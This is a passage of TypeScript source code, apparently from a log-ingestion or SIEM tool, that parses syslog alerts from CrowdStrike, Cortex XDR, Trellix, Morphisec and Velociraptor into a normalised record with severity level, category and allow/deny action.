  if (_isJsonDoc(line)) return null;
  if (!/crowdstrike|CrowdStrike|falcon.*sensor|event_simpleName=|CustomerIdHash=/i.test(line)) return null;
  if (!/event_simpleName=|ComputerName=|aid=|cid=/i.test(line)) return null;
  const eventName = line.match(/\bevent_simpleName[=:\s]+([^\s,;]+)/i)?.[1];
  const computer = line.match(/\bComputerName[=:\s]+([^\s,;]+)/i)?.[1]
    ?? line.match(/\bHostname[=:\s]+([^\s,;]+)/i)?.[1];
  const user = line.match(/\bUserName[=:\s]+([^\s,;]+)/i)?.[1];
  const fileName = line.match(/\bFileName[=:\s]+([^\s,;]+)/i)?.[1];
  const cmdLine = line.match(/\bCommandLine[=:\s]+"?([^",;]{0,200})"?/i)?.[1];
  const srcIp = line.match(/\bLocalAddressIP4[=:\s]+([\d.]+)/i)?.[1] || line.match(/\bRemoteAddressIP4[=:\s]+([\d.]+)/i)?.[1];
  const isThreat = /Detect|Prevent|Kill|Malware|Ransomware|LateralMovement|PrivilegeEscalation|DefenseEvasion|Credential/i.test(eventName || "");
  return {
    timestamp: new Date(),
    source: "crowdstrike-falcon",
    level: isThreat ? "error" : /SuspiciousActivity|UnknownApp/i.test(eventName || "") ? "warn" : "info",
    category: isThreat ? "threat" : "endpoint",
    message: `[CrowdStrike Falcon] event=${eventName || ""} host=${computer || ""} user=${user || ""} file="${fileName || ""}" cmd="${(cmdLine || "").substring(0, 100)}"`,
    sourceIp: safeIp(srcIp),
    hostname: computer,
    user: safeUser(user),
    action: isThreat ? "deny" : "allow",
    rawLine: line,
    parserUsed: "crowdstrike-falcon",
  };
}

// CrowdStrike Spotlight vulnerability syslog
//   spotlight: aid=... CVE=CVE-... severity=CRITICAL|HIGH product=... version=... status=open|closed
export function parseCrowdStrikeSpotlight(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/crowdstrike.*spotlight|spotlight.*crowdstrike|CrowdStrike.*CVE/i.test(line)) return null;
  if (!/CVE=|severity=|product=|remediationStatus=|hostInfo=/i.test(line)) return null;
  const cve = line.match(/\bCVE[=:\s]+(CVE-[\d-]+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+(\w+)/i)?.[1];
  const product = line.match(/\bproduct[=:\s]+([^\s,;]+)/i)?.[1];
  const hostname = line.match(/\bhostname[=:\s]+([^\s,;]+)/i)?.[1];
  const status = line.match(/\bremediationStatus[=:\s]+([^\s,;]+)/i)?.[1];
  const isHigh = /CRITICAL|HIGH/i.test(severity || "");
  return {
    timestamp: new Date(),
    source: "crowdstrike-spotlight",
    level: isHigh ? "error" : /MEDIUM/i.test(severity || "") ? "warn" : "info",
    category: "vulnerability",
    message: `[CrowdStrike Spotlight] ${cve || "vuln"} severity=${severity || ""} product=${product || ""} host=${hostname || ""} status=${status || ""}`,
    hostname,
    // NO action. This product REPORTS; it permits and refuses nothing, so a
    // hardcoded verdict asserted a fact it never stated. `allow` is the more
    // dangerous direction — a rule reading "not blocked" would treat every
    // unpatched critical finding as an allowed event. Same class as the
    // Inspector/Macie/SCC/Sumo/Panther verdicts removed in 2.1025.0.
    rawLine: line,
    parserUsed: "crowdstrike-spotlight",
  };
}

// CrowdStrike Identity Protection (Falcon Identity) syslog
//   falcon_identity: user=... riskScore=... alertType=BruteForce|PasswordSpray|GoldenTicket... host=...
export function parseCrowdStrikeIdentity(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/falcon.*identity|identity.*falcon|CrowdStrike.*identity|identity.*protection.*crowdstrike/i.test(line)) return null;
  if (!/riskScore=|alertType=|identity.*attack|identity.*threat/i.test(line)) return null;
  const user = line.match(/\buser[=:\s]+([^\s,;]+)/i)?.[1];
  const alertType = line.match(/\balertType[=:\s]+([^\s,;]+)/i)?.[1];
  const riskScore = line.match(/\briskScore[=:\s]+([\d.]+)/i)?.[1];
  const host = line.match(/\bhost[=:\s]+([^\s,;]+)/i)?.[1];
  const srcIp = line.match(/\bsrcIp[=:\s]+([\d.]+)/i)?.[1];
  const riskNum = parseFloat(riskScore || "0");
  return {
    timestamp: new Date(),
    source: "crowdstrike-identity",
    level: riskNum >= 70 ? "error" : riskNum >= 40 ? "warn" : "info",
    category: "authentication",
    message: `[CrowdStrike Identity] alertType=${alertType || ""} user=${user || ""} host=${host || ""} riskScore=${riskScore || ""}`,
    sourceIp: safeIp(srcIp),
    hostname: host,
    user: safeUser(user),
    action: "deny",
    rawLine: line,
    parserUsed: "crowdstrike-identity",
  };
}

// Palo Alto Cortex XDR syslog alert (expanded from existing JSON parser)
//   cortex_xdr: alert_id=... name=... severity=high|medium|low host_ip=... endpoint_name=...
//   description=... action_country=... actor_process_image_name=...
export function parseCortexXDRSyslog(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/cortex.*xdr|CortexXDR|xdr.*palo.*alto|Cortex XDR/i.test(line)) return null;
  if (!/alert_id=|severity=|endpoint_name=|host_ip=|actor_process/i.test(line)) return null;
  const alertId = line.match(/\balert_id[=:\s]+([^\s,;]+)/i)?.[1];
  const name = line.match(/\bname[=:\s]+"?([^",;]+)"?/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+(\w+)/i)?.[1];
  const hostname = line.match(/\bendpoint_name[=:\s]+([^\s,;]+)/i)?.[1];
  const hostIp = line.match(/\bhost_ip[=:\s]+([\d.]+)/i)?.[1];
  const process = line.match(/\bactor_process_image_name[=:\s]+([^\s,;]+)/i)?.[1];
  const action = line.match(/\baction_[a-z_]*[=:\s]+([^\s,;]+)/i)?.[1];
  const isHigh = /high|critical/i.test(severity || "");
  return {
    timestamp: new Date(),
    source: "cortex-xdr",
    level: isHigh ? "error" : /medium/i.test(severity || "") ? "warn" : "info",
    category: "threat",
    message: `[Cortex XDR] alert=${alertId || ""} "${name || ""}" severity=${severity || ""} host=${hostname || ""} process=${process || ""}`,
    sourceIp: safeIp(hostIp),
    hostname,
    action: /blocked|prevented|killed/i.test(action || "") ? "deny" : "allow",
    rawLine: line,
    parserUsed: "cortex-xdr-syslog",
  };
}

// Trellix/McAfee ePolicy Orchestrator (ePO) threat event syslog (expanded)
//   trellix_epo: ThreatName=... ThreatSeverity=... SystemName=... TaskName=... ThreatAction=...
//   ProductName=... DetectedDate=...
export function parseTrellixePOEvent(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/trellix|Trellix|McAfee/i.test(line)) return null;
  if (!/ThreatName=|ThreatSeverity=|ThreatAction=|ThreatCategory=|AnalyzerName=/i.test(line)) return null;
  const threat = line.match(/\bThreatName[=:\s]+"?([^",;]+)"?/i)?.[1];
  const severity = line.match(/\bThreatSeverity[=:\s]+(\d+)/i)?.[1];
  const system = line.match(/\bSystemName[=:\s]+([^\s,;]+)/i)?.[1];
  const action = line.match(/\bThreatAction[=:\s]+"?([^",;]+)"?/i)?.[1];
  const product = line.match(/\bAnalyzerName[=:\s]+"?([^",;]+)"?/i)?.[1];
  const category = line.match(/\bThreatCategory[=:\s]+"?([^",;]+)"?/i)?.[1];
  const sevNum = parseInt(severity || "0");
  const isBlocked = /blocked|cleaned|quarantine|deleted/i.test(action || "");
  return {
    timestamp: new Date(),
    source: "trellix-epo",
    level: sevNum >= 4 ? "error" : sevNum >= 2 ? "warn" : "info",
    category: "threat",
    message: `[Trellix ePO] threat="${threat || ""}" severity=${severity || ""} category=${category || ""} host=${system || ""} action="${action || ""}" product=${product || ""}`,
    hostname: system,
    action: isBlocked ? "deny" : "allow",
    rawLine: line,
    parserUsed: "trellix-epo-event",
  };
}

// Trellix Helix / Trellix XDR alert syslog
//   trellix_helix: rule_name=... severity=... src_ip=... dst_ip=... event_type=... action=block|allow
export function parseTrellixHelix(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/trellix.*helix|helix.*trellix|Trellix.*XDR|helix.*xdr/i.test(line)) return null;
  if (!/rule_name=|event_type=|src_ip=|dst_ip=|severity=/i.test(line)) return null;
  const ruleName = line.match(/\brule_name[=:\s]+"?([^",;]+)"?/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+(\w+)/i)?.[1];
  const srcIp = line.match(/\bsrc_ip[=:\s]+([\d.]+)/i)?.[1];
  const dstIp = line.match(/\bdst_ip[=:\s]+([\d.]+)/i)?.[1];
  const action = line.match(/\baction[=:\s]+(\w+)/i)?.[1];
  const eventType = line.match(/\bevent_type[=:\s]+([^\s,;]+)/i)?.[1];
  const isDeny = /block|deny|drop/i.test(action || "");
  return {
    timestamp: new Date(),
    source: "trellix-helix",
    level: /critical|high/i.test(severity || "") ? "error" : /medium/i.test(severity || "") ? "warn" : "info",
    category: "threat",
    message: `[Trellix Helix] rule="${ruleName || ""}" type=${eventType || ""} severity=${severity || ""} src=${srcIp || ""} dst=${dstIp || ""}`,
    sourceIp: safeIp(srcIp),
    destinationIp: safeIp(dstIp),
    action: isDeny ? "deny" : "allow",
    rawLine: line,
    parserUsed: "trellix-helix",
  };
}

// Morphisec Moving Target Defense (MTD) endpoint alert syslog
//   morphisec: alert_type=... process=... technique=... host=... severity=... status=blocked|detected
export function parseMorphisec(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/morphisec|Morphisec|MTD.*alert|moving.*target/i.test(line)) return null;
  if (!/alert_type=|technique=|process=|host=|severity=|status=/i.test(line)) return null;
  const alertType = line.match(/\balert_type[=:\s]+([^\s,;]+)/i)?.[1];
  const technique = line.match(/\btechnique[=:\s]+([^\s,;]+)/i)?.[1];
  const process = _kvqLoose(line, "process");
  const host = line.match(/\bhost[=:\s]+([^\s,;]+)/i)?.[1];
  const status = line.match(/\bstatus[=:\s]+(\w+)/i)?.[1];
  const severity = line.match(/\bseverity[=:\s]+(\w+)/i)?.[1];
  const isBlocked = /blocked/i.test(status || "");
  return {
    timestamp: new Date(),
    source: "morphisec",
    level: /critical|high/i.test(severity || "") ? "error" : "warn",
    category: "threat",
    message: `[Morphisec MTD] type=${alertType || ""} technique=${technique || ""} process=${process || ""} host=${host || ""} status=${status || ""}`,
    hostname: host,
    action: isBlocked ? "deny" : "allow",
    rawLine: line,
    parserUsed: "morphisec",
  };
}

// Velociraptor DFIR / Hunt endpoint syslog
//   velociraptor: client_id=... hunt_id=... flow_id=... artifact=... timestamp=...
export function parseVelociraptor(line: string): NormalizedLog | null {
  if (_isJsonDoc(line)) return null;
  if (!/velociraptor|Velociraptor/i.test(line)) return null;
  if (!/client_id=|hunt_id=|flow_id=|artifact=|ClientId=/i.test(line)) return null;
  const clientId = line.match(/\bclient_id[=:\s]+([^\s,;]+)/i)?.[1];
  const artifact = line.match(/\bartifact[=:\s]+([^\s,;]+)/i)?.[1];
  const huntId = line.match(/\bhunt_id[=:\s]+([^\s,;]+)/i)?.[1];
  const hostname = line.match(/\bhostname[=:\s]+([^\s,;]+)/i)?.[1];
  const isAlert = /windows\.detection|threat|suspicious|malware|persistence|privilege/i.test(artifact || "");
  return {
    timestamp: new Date(),
    source: "velociraptor",
    level: isAlert ? "warn" : "info",
    category: isAlert ? "threat" : "endpoint",
    message: `[Velociraptor] artifact=${artifact || ""} client=${clientId || ""} host=${hostname || ""} hunt=${huntId || ""}`,
    hostname,
    action: isAlert ? "deny" : "allow",
    rawLine: line,
    parserUsed: "velociraptor",
  };
}
